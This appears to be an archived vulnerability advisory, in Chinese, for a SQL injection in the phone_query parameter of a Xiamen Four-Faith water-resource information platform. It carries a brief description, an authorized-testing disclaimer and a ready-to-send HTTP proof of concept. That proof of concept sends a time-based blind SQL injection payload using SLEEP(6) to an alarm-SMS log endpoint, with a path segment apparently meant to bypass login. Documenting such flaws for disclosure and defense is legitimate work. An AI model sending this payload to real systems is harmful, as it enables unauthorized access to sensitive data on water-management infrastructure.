---
title: 厦门四信通信科技有限公司水利信息化平台phone_query参数存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 厦门四信通信科技有限公司水利信息化平台
published: '2025-12-31'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10566.html
biupoc_url: https://poc.biu.life/ti/qhHkqAkRTI-54dEdfpODXYSAtQgCOlT09C--O2nHv2WRQnowOn_vNbQLS_b4qJ4juxKcbY7KZrEuePh-jaP1oPn6YYzwO-F5dma2XQ1cIDc054wrGgr98Pksoh77BHV7r1m_ujBE9qYDXeIP_wB3KXazkUETfMRooKk
references:
- https://ddpoc.com/DVB-2025-10566.html
---

# 厦门四信通信科技有限公司水利信息化平台phone_query参数存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qhHkqAkRTI-54dEdfpODXYSAtQgCOlT09C--O2nHv2WRQnowOn_vNbQLS_b4qJ4juxKcbY7KZrEuePh-jaP1oPn6YYzwO-F5dma2XQ1cIDc054wrGgr98Pksoh77BHV7r1m_ujBE9qYDXeIP_wB3KXazkUETfMRooKk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：厦门四信通信科技有限公司水利信息化平台
- **收录日期**：2025-12-31
- **PoC 状态**：Public

## 描述

厦门四信通信科技有限公司水利信息化平台phone_query参数存在SQL注入漏洞,攻击者可通过该漏洞获取敏感信息。

## PoC

```http
GET /stAlarmSmsSendLog/index.do;userLogin.do;?phone_query=%27%20AND%20(SELECT%209908%20FROM%20(SELECT(SLEEP(6)))Ikoi)--%20Bbt HTTP/1.1
Host:
```

独立文件：[`pocs/2025/2025_厦门四信通信科技有限公司水利信息化平台phone-query参数存在sql注入漏洞.http`](../../pocs/2025/2025_厦门四信通信科技有限公司水利信息化平台phone-query参数存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10566.html
- https://ddpoc.com/DVB-2025-10566.html
